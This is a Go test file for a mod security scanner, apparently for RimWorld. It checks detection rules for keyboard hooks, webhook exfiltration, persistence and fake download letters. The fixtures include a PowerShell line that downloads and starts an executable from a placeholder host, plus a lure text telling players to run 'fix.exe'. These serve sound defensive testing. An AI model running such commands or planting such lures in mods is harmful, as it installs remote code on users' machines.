package modsec

import (
	"context"
	"path/filepath"
	"strings"
	"testing"
)

// rule05Rate rates one loaded DLL (Assemblies/Mod.dll) whose methods reach the given roots
// and whose letters' buttons reach the given letter roots.
func rule05Rate(roots, letters []Root) *Report {
	d := &DLL{SHA256: "r05", Managed: true, Name: "Mod", Roots: roots, Letters: letters}
	for _, r := range append(append([]Root(nil), roots...), letters...) {
		d.Bits |= r.Bits
	}
	r := &Report{DLLs: []FileDLL{{Rel: "Assemblies/Mod.dll", SHA256: d.SHA256}}, dlls: []*DLL{d}}
	r.rate()
	return r
}

func rule05Level(r *Report, rule string) Level {
	if h := hit(r, rule); h != nil {
		return h.Level
	}
	return ""
}

// 05 §4.3 security.injection: keyboard hooks and sending data within two calls is error
// (high); hooks alone are information. security.exfil: a Discord webhook or Telegram bot
// address and the network is error; paste sites, file hosts, tunnels and numeric addresses
// with the network are information.
func TestRule05InjectionHooksAndExfilEndpoints(t *testing.T) {
	t.Parallel()
	if lv := rule05Level(rule05Rate([]Root{{Bits: Hook | Upload | Net, Method: "K.Run"}}, nil), RuleInjection); lv != High {
		t.Errorf("hooks and sending: injection %q, want high", lv)
	}
	if r := rule05Rate([]Root{{Bits: Hook | Native, Method: "K.Run"}}, nil); len(r.Hits) != 0 {
		t.Errorf("hooks alone: %+v, want information", r.Hits)
	}
	for _, b := range []Bit{SWebhook, STelegramBot} {
		if lv := rule05Level(rule05Rate([]Root{{Bits: b | SURL | Net, Method: "S.Send"}}, nil), RuleExfil); lv != High {
			t.Errorf("%v and the network: exfil %q, want high", b.Names(), lv)
		}
	}
	for _, b := range []Bit{SPaste, SFileHost, STunnel, SRawIP} {
		if r := rule05Rate([]Root{{Bits: b | SURL | Net, Method: "S.Send"}}, nil); len(r.Hits) != 0 {
			t.Errorf("%v and the network: %+v, want information", b.Names(), r.Hits)
		}
	}
}

// 05 §4.3 security.persistence: autostart places or Defender exclusions with a program start
// or a registry write within two calls is error (high); the places alone are information.
func TestRule05PersistenceStartOrRegistry(t *testing.T) {
	t.Parallel()
	for _, b := range []Bit{SAutostart | Process, SAutostart | Registry, SDefender | Process, SDefender | Registry} {
		if lv := rule05Level(rule05Rate([]Root{{Bits: b, Method: "P.Install"}}, nil), RulePersistence); lv != High {
			t.Errorf("%v: persistence %q, want high", b.Names(), lv)
		}
	}
	if r := rule05Rate([]Root{{Bits: SAutostart | SDefender | WriteFile | Net, Method: "P.Install"}}, nil); len(r.Hits) != 0 {
		t.Errorf("the places alone: %+v, want information", r.Hits)
	}
}

// 05 §4.3 security.fake-letter: a letter button that opens a link to a program without lure
// wording is warning (medium); with lure wording and an untrusted link it is error (high); the
// same from the Mod's settings window, or a dialog button that only starts a program, is
// information.
func TestRule05FakeLetterLevels(t *testing.T) {
	t.Parallel()
	if lv := rule05Level(rule05Rate(nil, []Root{{Bits: OpenURL | SPayload | SURL | Letter, Method: "Notice.Show"}}), RuleFakeLetter); lv != Medium {
		t.Errorf("program link without lure: %q, want medium", lv)
	}
	lure := Root{Bits: OpenURL | SURL | SLure | Letter, Untrusted: true, Method: "Notice.Show"}
	if lv := rule05Level(rule05Rate(nil, []Root{lure}), RuleFakeLetter); lv != High {
		t.Errorf("lure and untrusted link: %q, want high", lv)
	}
	lure.Method = "MyModSettings.DoWindowContents"
	if r := rule05Rate(nil, []Root{lure}); len(r.Hits) != 0 {
		t.Errorf("from the settings window: %+v, want information", r.Hits)
	}
	if r := rule05Rate(nil, []Root{{Bits: Process | Letter, Method: "Notice.Show"}}); len(r.Hits) != 0 {
		t.Errorf("a button that starts a program: %+v, want information", r.Hits)
	}
}

// 05 §5.7 "What is read": the whole Mod folder except .git, .svn and .rimarcho; media inside
// content folders (Textures …) are not opened, media elsewhere are; a script's first 256 KB are
// searched for download and run commands, not what follows.
func TestRule05WhatTheScanReads(t *testing.T) {
	t.Parallel()
	for _, skipped := range []string{".git/objects/a.png", ".svn/a.png", ".rimarcho/a.png", "Textures/UI/a.png"} {
		if r := scan(t, map[string][]byte{skipped: pe()}); len(r.Hits) != 0 {
			t.Errorf("%s was opened: %+v", skipped, r.Hits)
		}
	}
	for _, read := range []string{"1.5/Assemblies/a.png", "Misc/a.png"} {
		if r := scan(t, map[string][]byte{read: pe()}); hit(r, RulePrograms) == nil {
			t.Errorf("%s was not opened", read)
		}
	}
	cmd := []byte("\r\npowershell -c Invoke-WebRequest http://example.invalid/x -OutFile x.exe; start x.exe\r\n")
	pad := make([]byte, 256<<10)
	for i := range pad {
		pad[i] = 'x'
	}
	if r := scan(t, map[string][]byte{"run.bat": append([]byte("rem\r\n"), cmd...)}); hit(r, RulePrograms) == nil {
		t.Error("a download-and-run script was not found")
	}
	if r := scan(t, map[string][]byte{"run.bat": append(pad, cmd...)}); len(r.Hits) != 0 {
		t.Errorf("past the first 256 KB was searched: %+v", r.Hits)
	}
}

// 05 §5.7 "What is read", Texts: only XML under Keyed, DefInjected, Defs and Patches is read
// for letter texts with links.
func TestRule05TextsOnlyFromTextFolders(t *testing.T) {
	t.Parallel()
	letter := []byte(`<LanguageData><M_LetterText>Download the fix from http://example.invalid/fix.exe and run it.</M_LetterText></LanguageData>`)
	for _, dir := range []string{"Languages/English/Keyed", "Languages/English/DefInjected/ThingDef", "Defs", "1.6/Patches"} {
		if r := scan(t, map[string][]byte{dir + "/T.xml": letter}); hit(r, RuleFakeLetter) == nil || len(r.Texts) != 1 {
			t.Errorf("%s: texts %+v hits %+v", dir, r.Texts, r.Hits)
		}
	}
	for _, rp := range []string{"About/About.xml", "Notes/T.xml"} {
		if r := scan(t, map[string][]byte{rp: letter}); len(r.Texts) != 0 || len(r.Hits) != 0 {
			t.Errorf("%s was read for texts: %+v %+v", rp, r.Texts, r.Hits)
		}
	}
}

// 05 §5.7 "Letters": trusted letter hosts are Steam, GitHub, GitLab and the game's site and
// wiki, but not their release downloads or raw files.
func TestRule05TrustedLetterHosts(t *testing.T) {
	t.Parallel()
	for u, want := range map[string]bool{
		"https://steamcommunity.com/sharedfiles/filedetails/?id=1": true,
		"https://store.steampowered.com/app/294100":                true,
		"https://github.com/a/b":                                   true,
		"https://gitlab.com/a/b/-/wikis/home":                      true,
		"https://rimworldwiki.com/wiki/Mods":                       true,
		"https://ludeon.com/forums":                                true,
		"https://github.com/a/b/releases/download/v1/fix.zip":      false,
		"https://raw.githubusercontent.com/a/b/main/fix.exe":       false,
		"https://github.com/a/b/raw/main/fix.exe":                  false,
		"https://gitlab.com/a/b/-/raw/main/fix.exe":                false,
		"https://example.invalid/fix":                              false,
	} {
		if got := trustedHost(u); got != want {
			t.Errorf("trustedHost(%s) = %v, want %v", u, got, want)
		}
	}
}

// 05 §5.7 "Level": a DLL outside Assemblies gives at most medium unless a loaded DLL can load
// DLLs; a well-known library is recognised by SHA-256 in libraries.json, never by its name.
func TestRule05OutsideAssembliesAndLibraries(t *testing.T) {
	t.Parallel()
	run := Root{Bits: Download | WriteFile | Process | Net, Method: "U.Run"}
	rate := func(files []FileDLL, dlls []*DLL) *Report {
		r := &Report{DLLs: files, dlls: dlls}
		r.rate()
		return r
	}
	outside := &DLL{SHA256: "o", Managed: true, Name: "Tool", Roots: []Root{run}, Bits: run.Bits}
	if lv := rule05Level(rate([]FileDLL{{Rel: "Source/bin/Tool.dll", SHA256: "o"}}, []*DLL{outside}), RuleDownloadRun); lv != Medium {
		t.Errorf("outside Assemblies alone: %q, want medium", lv)
	}
	loader := &DLL{SHA256: "l", Managed: true, Name: "Loader", Bits: LoadFile}
	if lv := rule05Level(rate([]FileDLL{{Rel: "Source/bin/Tool.dll", SHA256: "o"}, {Rel: "Assemblies/Loader.dll", SHA256: "l"}}, []*DLL{outside, loader}), RuleDownloadRun); lv != High {
		t.Errorf("outside Assemblies with a loaded DLL that loads DLLs: %q, want high", lv)
	}
	if r := scan(t, map[string][]byte{"Assemblies/0Harmony.dll": fixture(t, "SecDownloadrun")}); rule05Level(r, RuleDownloadRun) != High {
		t.Errorf("a library's file name with another hash: %+v, want high", r.Hits)
	}
	for sha, name := range libraries() {
		if knownLibrary(sha) != name || len(sha) != 64 {
			t.Errorf("libraries.json entry %q %q is not by SHA-256", sha, name)
		}
	}
}

// 05 §5.7 "What is read": a DLL over 64 MB is not read and leaves the scan not fully read;
// text XML over 8 MB per file, or past 128 MB per Mod, is not read either.
func TestRule05ScanSizeLimits(t *testing.T) {
	if MaxDLL != 64<<20 {
		t.Fatalf("MaxDLL is %d, want 64 MB", MaxDLL)
	}
	big := make([]byte, MaxDLL+1)
	big[0], big[1] = 'M', 'Z'
	if r := scan(t, map[string][]byte{"Assemblies/Big.dll": big}); r.Level != Unknown || len(r.Incomplete) == 0 {
		t.Errorf("a DLL over 64 MB: level %q incomplete %v", r.Level, r.Incomplete)
	}
	if r := scan(t, map[string][]byte{"Assemblies/Small.dll": big[:MaxDLL]}); len(r.Incomplete) == 0 || strings.Contains(strings.Join(r.Incomplete, " "), "64 MB") {
		t.Errorf("a 64 MB file is read (and found not .NET): %v", r.Incomplete)
	}
	// the text limits, through the size a listing reports (no 128 MB written)
	dir := modDir(t, map[string][]byte{"Languages/English/Keyed/A.xml": []byte("<LanguageData/>")})
	p := filepath.Join(dir, "Languages", "English", "Keyed", "A.xml")
	text := func(before, size int64) []string {
		s := newModScan(context.Background(), "", nil)
		s.xml = before
		if _, err := s.content(p, "Languages/English/Keyed/A.xml", size); err != nil {
			t.Fatal(err)
		}
		return s.r.Incomplete
	}
	if inc := text(0, 8<<20); len(inc) != 0 {
		t.Errorf("an 8 MB text file was not read: %v", inc)
	}
	if inc := text(0, 8<<20+1); len(inc) == 0 {
		t.Error("a text file over 8 MB was read")
	}
	if inc := text(128<<20-100, 100); len(inc) != 0 {
		t.Errorf("128 MB of text was not read: %v", inc)
	}
	if inc := text(128<<20-100, 101); len(inc) == 0 {
		t.Error("text past 128 MB per Mod was read")
	}
}

// 05 §5.7 "Level": with no rule met, a scan that could not read something (native code, a DLL
// that is not .NET) is "not fully read", never "Nothing found".
func TestRule05IncompleteIsNeverNothingFound(t *testing.T) {
	t.Parallel()
	r := scan(t, map[string][]byte{"Assemblies/Native.dll": []byte("MZ not a .NET assembly"), "Plugins/x.so": []byte("\x7fELF")})
	if r.Level != Unknown || len(r.Incomplete) == 0 {
		t.Errorf("level %q incomplete %v, want %q", r.Level, r.Incomplete, Unknown)
	}
	if r := scan(t, map[string][]byte{"About/About.xml": []byte("<ModMetaData/>")}); r.Level != None {
		t.Errorf("an empty Mod: level %q, want %q", r.Level, None)
	}
}

// 05 §5.7 "Libraries": a Mod's unchanged copies of files RimWorld ships are not rated, and a
// report made before the list named them is rated again from what is stored, without reading
// the Mod. A changed copy is rated as before.
func TestRule05GameFilesNotRated(t *testing.T) {
	game := ""
	for sha, name := range libraries() {
		if name == "System.Private.Xml.dll" {
			game = sha
		}
	}
	if game == "" {
		t.Fatal("libraries.json does not name the game's System.Private.Xml.dll")
	}
	run := Root{Method: "A.Go", Bits: Net | Download | Process}
	for _, x := range []struct {
		sha  string
		want Level
		libs int
	}{{game, None, 1}, {strings.Repeat("0", 64), High, 0}} {
		c := newMemCache()
		c.PutDLL(&DLL{SHA256: x.sha, Managed: true, Name: "System.Private.Xml", Roots: []Root{run}, Bits: run.Bits})
		c.PutMod("k", &Report{Version: Version, DLLs: []FileDLL{{Rel: "1.5/Assemblies/System.Private.Xml.dll", SHA256: x.sha}},
			Hits: []Hit{{Rule: RuleDownloadRun, Level: High}}, Level: High, Caps: Net | Process, Net: NetUses})
		r, ok := CachedHead("k", c)
		if !ok || r.Level != x.want || r.Libs != x.libs || (x.libs > 0) != (len(r.Hits) == 0 && r.Caps == 0 && r.Net == NetNone) {
			t.Errorf("%s: %v %+v, want %q", x.sha[:8], ok, r, x.want)
		}
		if kept, _ := c.Mod("k"); kept.Libs != x.libs {
			t.Errorf("%s: the new rating is not stored", x.sha[:8])
		}
	}
	c := newMemCache()
	c.PutMod("k", &Report{Version: Version, DLLs: []FileDLL{{Rel: "Assemblies/x.dll", SHA256: game}}, Level: High})
	if _, ok := CachedHead("k", c); ok {
		t.Error("a report whose DLL reports are gone was used with its old rating")
	}
}
